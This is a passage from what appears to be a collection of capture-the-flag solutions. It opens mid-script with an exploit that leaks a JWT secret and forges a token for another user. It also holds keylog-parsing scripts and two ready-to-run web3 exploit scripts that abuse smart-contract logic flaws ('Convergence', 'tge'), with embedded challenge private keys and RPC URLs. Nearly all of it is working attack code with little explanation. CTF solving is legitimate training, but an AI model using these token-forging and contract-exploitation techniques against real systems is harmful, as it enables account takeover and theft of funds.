    
    return False

def main():
    register_and_login()
    secret = leak_jwt_secret()
    
    # Target User: mike.wilson (ID 4 based on seed data)
    # We can fetch his email.
    target_user_id = 4
    target_username = "mike.wilson"
    
    token = forge_token(secret, target_user_id, target_username)
    
    if get_flag(token):
        pass
    else:
        print("[-] Failed to retrieve flag.")

if __name__ == "__main__":
    main()


## 6. Tattletale

### Reconstructed Keylog (full_keylog.txt)
```text
ls [ENTER]
whoami [ENTER]
echo "Yey you finally decrypt me :)" [ENTER]
echo "Just a little more steps ok?" [ENTER]
env > whatisthis [ENTER]
od whatisthis > whatisthis.baboi [ENTER]
openssl enc -aes-256-cbc -salt -pass pass:letsseethepassword [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS]hmmm [BS] [BS] [BS] [BS]thepasswordisjajajaja [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS]4_g00d_fr1en [BS] [BS]3nD_in_n33D -in whatisthis.baboi -out whatisthis.enc [ENTER]
echo "Ok go for it! The flag is in env btw" [ENTER]
L_CTRLcls [ENTER]
whoami [ENTER]
echo "Yey you finally decrypt me :)" [ENTER]
echo "Just a little more steps ok?" [ENTER]
env > whatisthis [ENTER]
od whatisthis > whatisthis.baboi [ENTER]
openssl enc -aes-256-cbc -salt -pass pass:letsseethepassword [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS]hmmm [BS] [BS] [BS] [BS]thepasswordisjajajaja [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS] [BS]4_g00d_fr1en [BS] [BS]3nD_in_n33D -in whatisthis.baboi -out whatisthis.enc [ENTER]
echo "Ok go for it! The flag is in env btw" [ENTER]
L_CTRLc
```

### parse_keylog.py
```python
import struct

# Standard Linux input_event structure (64-bit)
# struct input_event {
#     struct timeval time; // 16 bytes (8 bytes sec, 8 bytes usec)
#     unsigned short type; // 2 bytes
#     unsigned short code; // 2 bytes
#     unsigned int value;  // 4 bytes
# };
# Total: 24 bytes

EV_KEY = 1

KEY_MAP = {
    1: ("ESC", "ESC"), 2: ("1", "!"), 3: ("2", "@"), 4: ("3", "#"), 5: ("4", "$"), 6: ("5", "%"), 7: ("6", "^"), 8: ("7", "&"), 9: ("8", "*"), 10: ("9", "("), 11: ("0", ")"),
    12: ("-", "_"), 13: ("=", "+"), 14: ("BACKSPACE", "BACKSPACE"), 15: ("TAB", "TAB"), 16: ("q", "Q"), 17: ("w", "W"), 18: ("e", "E"), 19: ("r", "R"), 20: ("t", "T"),
    21: ("y", "Y"), 22: ("u", "U"), 23: ("i", "I"), 24: ("o", "O"), 25: ("p", "P"), 26: ("[", "{"), 27: ("]", "}"), 28: ("ENTER", "ENTER"), 29: ("L_CTRL", "L_CTRL"),
    30: ("a", "A"), 31: ("s", "S"), 32: ("d", "D"), 33: ("f", "F"), 34: ("g", "G"), 35: ("h", "H"), 36: ("j", "J"), 37: ("k", "K"), 38: ("l", "L"), 39: (";", ":"),
    40: ("'", '"'), 41: ("`", "~"), 42: ("L_SHIFT", "L_SHIFT"), 43: ("\\", "|"), 44: ("z", "Z"), 45: ("x", "X"), 46: ("c", "C"), 47: ("v", "V"), 48: ("b", "B"),
    49: ("n", "N"), 50: ("m", "M"), 51: (",", "<"), 52: (".", ">"), 53: ("/", "?"), 54: ("R_SHIFT", "R_SHIFT"), 56: ("L_ALT", "L_ALT"), 57: ("SPACE", "SPACE"),
    58: ("CAPSLOCK", "CAPSLOCK"),
}

def parse_keylog(filename):
    shift = False
    caps_lock = False
    buffer = ""
    with open(filename, "rb") as f:
        while True:
            chunk = f.read(24)
            if not chunk:
                break
            
            if len(chunk) < 24:
                continue
                
            sec, usec, ev_type, ev_code, ev_value = struct.unpack("QQHHI", chunk)
            
            if ev_type == EV_KEY:
                if ev_code in [42, 54]: # L_SHIFT, R_SHIFT
                    shift = (ev_value > 0)
                    continue
                
                if ev_value == 1: # Key press
                    keys = KEY_MAP.get(ev_code, (None, None))
                    if not keys[0]:
                        continue
                        
                    if ev_code == 58: # CAPSLOCK
                        caps_lock = not caps_lock
                        continue
                        
                    key_normal, key_shifted = keys
                    
                    if len(key_normal) == 1 and 'a' <= key_normal <= 'z':
                        is_upper = shift ^ caps_lock
                        key = key_shifted if is_upper else key_normal
                    else:
                        key = key_shifted if shift else key_normal
                    
                    if key == "ENTER":
                        print(f"RECONSTRUCTED: {buffer}")
                        buffer = ""
                    elif key == "BACKSPACE":
                        buffer = buffer[:-1]
                    elif key == "SPACE":
                        buffer += " "
                    elif len(key) == 1:
                        buffer += key
                    else:
                        pass

if __name__ == "__main__":
    parse_keylog("cron.aseng")
```

### parse_od.py
```python
import re

def od_to_text(filename):
    with open(filename, "r") as f:
        lines = f.readlines()
    
    result = bytearray()
    for line in lines:
        parts = line.split()
        if len(parts) < 2:
            continue
        
        # Skip the address part
        for word in parts[1:]:
            if not re.match(r'^[0-7]+$', word):
                continue
            
            # Convert octal word to 16-bit integer
            val = int(word, 8)
            # Handle little-endian: low byte comes first in od output if it's 2-byte units
            # Standard od -b would be easier, but this is od default (2-byte octal)
            # 072056 -> 0x742E. In little endian memory this is 0x2E 0x74.
            # But the 'od' display shows the 16-bit value. 
            # 072056 = 0x742E.
            # Byte 1: 0x2E, Byte 2: 0x74? Let's try both.
            
            b1 = val & 0xFF
            b2 = (val >> 8) & 0xFF
            result.append(b1)
            result.append(b2)
            
    return result.decode('utf-16le', errors='ignore') # If it was 16-bit? No, env is usually ASCII/UTF8

def od_to_text_bytes(filename):
    with open(filename, "r") as f:
        lines = f.readlines()
    
    result = bytearray()
    for line in lines:
        parts = line.split()
        if len(parts) < 2:
            continue
            
        for word in parts[1:]:
            try:
                val = int(word, 8)
                # od (default) prints 2-byte octal shorts. 
                # On x86, it's usually little-endian.
                # Let's just append the bytes.
                result.append(val & 0xFF)
                result.append((val >> 8) & 0xFF)
            except ValueError:
                continue
    return result

if __name__ == "__main__":
    res = od_to_text_bytes("whatisthis.dec")
    print(res.decode('ascii', errors='ignore'))
```


## 7. Convergence
from web3 import Web3
from eth_abi import encode

# Challenge Constants
RPC_URL = "http://challenges.1pc.tf:54625/abebf800-5fa7-4840-af53-a957ca83fd83"
PRIVKEY = "0799e3ec0a2a60cfa6eff2af54a7a5c899418b9b422e8630e9475485c199b18f"
SETUP_ADDR = "0xfa5fa413f10B699665087C31d6349512838F2F32"
WALLET_ADDR = "0xA88e0f9709FF954dEFa64Cc61f4eE98B15Ba4B13"
w3 = Web3(Web3.HTTPProvider(RPC_URL))
if not w3.is_connected():
    print("Failed to connect to RPC")
    exit(1)

account = w3.eth.account.from_key(PRIVKEY)
print(f"Using account: {account.address}")

# Setup ABI
setup_abi = [
    {
        "inputs": [],
        "name": "challenge",
        "outputs": [{"internalType": "contract Challenge", "name": "", "type": "address"}],
        "stateMutability": "view",
        "type": "function",
    },
    {
        "inputs": [{"internalType": "bytes", "name": "agreement", "type": "bytes"}],
        "name": "bindPact",
        "outputs": [],
        "stateMutability": "nonpayable",
        "type": "function",
    },
    {
        "inputs": [],
        "name": "isSolved",
        "outputs": [{"internalType": "bool", "name": "", "type": "bool"}],
        "stateMutability": "view",
        "type": "function",
    }
]

setup = w3.eth.contract(address=SETUP_ADDR, abi=setup_abi)
CHALLENGE_ADDR = setup.functions.challenge().call()
print(f"Challenge address: {CHALLENGE_ADDR}")

# Challenge ABI
challenge_abi = [
    {
        "inputs": [],
        "name": "registerSeeker",
        "outputs": [],
        "stateMutability": "nonpayable",
        "type": "function",
    },
    {
        "inputs": [{"internalType": "bytes", "name": "truth", "type": "bytes"}],
        "name": "transcend",
        "outputs": [],
        "stateMutability": "nonpayable",
        "type": "function",
    }
]

challenge = w3.eth.contract(address=CHALLENGE_ADDR, abi=challenge_abi)

# Construct truth payload
# struct SoulFragment { address vessel; uint256 essence; bytes resonance; }
# Payload decoding: (SoulFragment[], bytes32, uint32, address, address)
# SoulFragment tuple: (address, uint256, bytes)

# We need totalEssence >= 1000 ether
# Each fragment essence must be <= 100 ether (checked in Setup.bindPact)
# So we use 10 fragments of 100 ether each.
essence_per_fragment = w3.to_wei(100, 'ether')
fragments = [
    (WALLET_ADDR, essence_per_fragment, b"") for _ in range(10)
]

payload_types = ["(address,uint256,bytes)[]", "bytes32", "uint32", "address", "address"]
payload_data = [
    fragments,
    b"\x00" * 32, # random bytes32
    0,            # random uint32
    WALLET_ADDR,  # binder / invoker
    WALLET_ADDR   # witness (must be self in transcend)
]

truth = encode(payload_types, payload_data)

def send_tx(call_func):
    tx = call_func.build_transaction({
        'from': account.address,
        'nonce': w3.eth.get_transaction_count(account.address),
        'gas': 2000000,
        'gasPrice': w3.eth.gas_price
    })
    signed_tx = w3.eth.account.sign_transaction(tx, PRIVKEY)
    tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
    print(f"Sent TX: {tx_hash.hex()}")
    return w3.eth.wait_for_transaction_receipt(tx_hash)

print("1. Registering as a seeker...")
try:
    send_tx(challenge.functions.registerSeeker())
except Exception as e:
    print(f"Seeker registration might have already been done: {e}")

print("2. Chronicling the truth payload on Setup contract...")
send_tx(setup.functions.bindPact(truth))

print("3. Calling transcend on Challenge contract...")
send_tx(challenge.functions.transcend(truth))

if setup.functions.isSolved().call():
    print("SUCCESS: Challenge Solved!")
else:
    print("FAILED: Challenge not solved yet.")


## 8. tge


from web3 import Web3

# ==============================================================================
# CHALLENGE CREDENTIALS
# ==============================================================================
RPC_URL = "http://challenges.1pc.tf:45975/59d65496-c608-4510-bc20-fe2befe1597b"
PRIVATE_KEY = "32c56652bcfc63eeae210c8dbd06972a8544c971d7c0f297faf1670a2476455a"
SETUP_ADDRESS = "0xD2510B375b0a460abC3BA1c2Ca6c16976d2bD6d8"

# ==============================================================================
# Minimal ABIs
# ==============================================================================
SETUP_ABI = [
    {"inputs": [], "name": "tge", "outputs": [{"internalType": "address", "name": "", "type": "address"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "token", "outputs": [{"internalType": "address", "name": "", "type": "address"}], "stateMutability": "view", "type": "function"},
    {"inputs": [{"internalType": "bool", "name": "_tge", "type": "bool"}], "name": "enableTge", "outputs": [], "stateMutability": "nonpayable", "type": "function"},
    {"inputs": [], "name": "isSolved", "outputs": [{"internalType": "bool", "name": "", "type": "bool"}], "stateMutability": "view", "type": "function"}
]
TGE_ABI = [
    {"inputs": [], "name": "buy", "outputs": [], "stateMutability": "nonpayable", "type": "function"},
    {"inputs": [{"internalType": "uint256", "name": "tier", "type": "uint256"}], "name": "upgrade", "outputs": [], "stateMutability": "nonpayable", "type": "function"}
]
TOKEN_ABI = [
    {"inputs": [{"internalType": "address", "name": "spender", "type": "address"}, {"internalType": "uint256", "name": "value", "type": "uint256"}], "name": "approve", "outputs": [{"internalType": "bool", "name": "", "type": "bool"}], "stateMutability": "nonpayable", "type": "function"}
]
# ==============================================================================

w3 = Web3(Web3.HTTPProvider(RPC_URL))
account = w3.eth.account.from_key(PRIVATE_KEY)
player = account.address

print(f"Connected as: {player}")

# Initialize Setup contract
setup_contract = w3.eth.contract(address=SETUP_ADDRESS, abi=SETUP_ABI)

# 1. Discover TGE and Token addresses
print("Discovering contract addresses...")
TGE_ADDRESS = setup_contract.functions.tge().call()
TOKEN_ADDRESS = setup_contract.functions.token().call()
print(f"TGE Address: {TGE_ADDRESS}")
print(f"Token Address: {TOKEN_ADDRESS}")

tge_contract = w3.eth.contract(address=TGE_ADDRESS, abi=TGE_ABI)
token_contract = w3.eth.contract(address=TOKEN_ADDRESS, abi=TOKEN_ABI)

def send_tx(tx):
    tx['nonce'] = w3.eth.get_transaction_count(player)
    signed_tx = w3.eth.account.sign_transaction(tx, PRIVATE_KEY)
    print(f"Signing TX...")
    # Fix for web3 v6 compatibility
    raw_tx = getattr(signed_tx, 'raw_transaction', getattr(signed_tx, 'rawTransaction', None))
    tx_hash = w3.eth.send_raw_transaction(raw_tx)
    print(f"Sent TX: {tx_hash.hex()}")
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    if receipt.status != 1:
        raise Exception(f"Transaction failed: {receipt.transactionHash.hex()}")
    return receipt

def main():
    # 1. Approve TGE to spend tokens
    print("\nStep 1: Approving 15 tokens for TGE...")
    tx = token_contract.functions.approve(TGE_ADDRESS, 15).build_transaction({
        'from': player,
        'gas': 100000,
        'gasPrice': w3.eth.gas_price
    })
    send_tx(tx)

    # 2. Buy Tier 1
    print("Step 2: Buying Tier 1...")
    tx = tge_contract.functions.buy().build_transaction({
        'from': player,
        'gas': 200000,
        'gasPrice': w3.eth.gas_price
    })
    send_tx(tx)

    # 3. Disable TGE to trigger snapshot (while supply 2/3 is 0)
    print("Step 3: Triggering exploit snapshot (enableTge(False))...")
    tx = setup_contract.functions.enableTge(False).build_transaction({
        'from': player,
        'gas': 150000,
        'gasPrice': w3.eth.gas_price
    })
    send_tx(tx)

    # 4. Re-enable TGE
    print("Step 4: Re-enabling TGE for upgrades...")
    tx = setup_contract.functions.enableTge(True).build_transaction({
        'from': player,
        'gas': 100000,
        'gasPrice': w3.eth.gas_price
    })
    send_tx(tx)

    # 5. Upgrade to Tier 2
    print("Step 5: Upgrading to Tier 2...")
    tx = tge_contract.functions.upgrade(2).build_transaction({
        'from': player,
        'gas': 250000,
        'gasPrice': w3.eth.gas_price
    })
    send_tx(tx)

    # 6. Upgrade to Tier 3
    print("Step 6: Upgrading to Tier 3...")
    tx = tge_contract.functions.upgrade(3).build_transaction({
        'from': player,
        'gas': 250000,
        'gasPrice': w3.eth.gas_price
    })
    send_tx(tx)

    # 7. Check if solved
    is_solved = setup_contract.functions.isSolved().call({'from': player})
    print(f"\nFinal Check: isSolved = {is_solved}")
    
    if is_solved:
        print("\nSUCCESS! Go to the launcher page and click 'Get Flag'.")

if __name__ == "__main__":
    main()
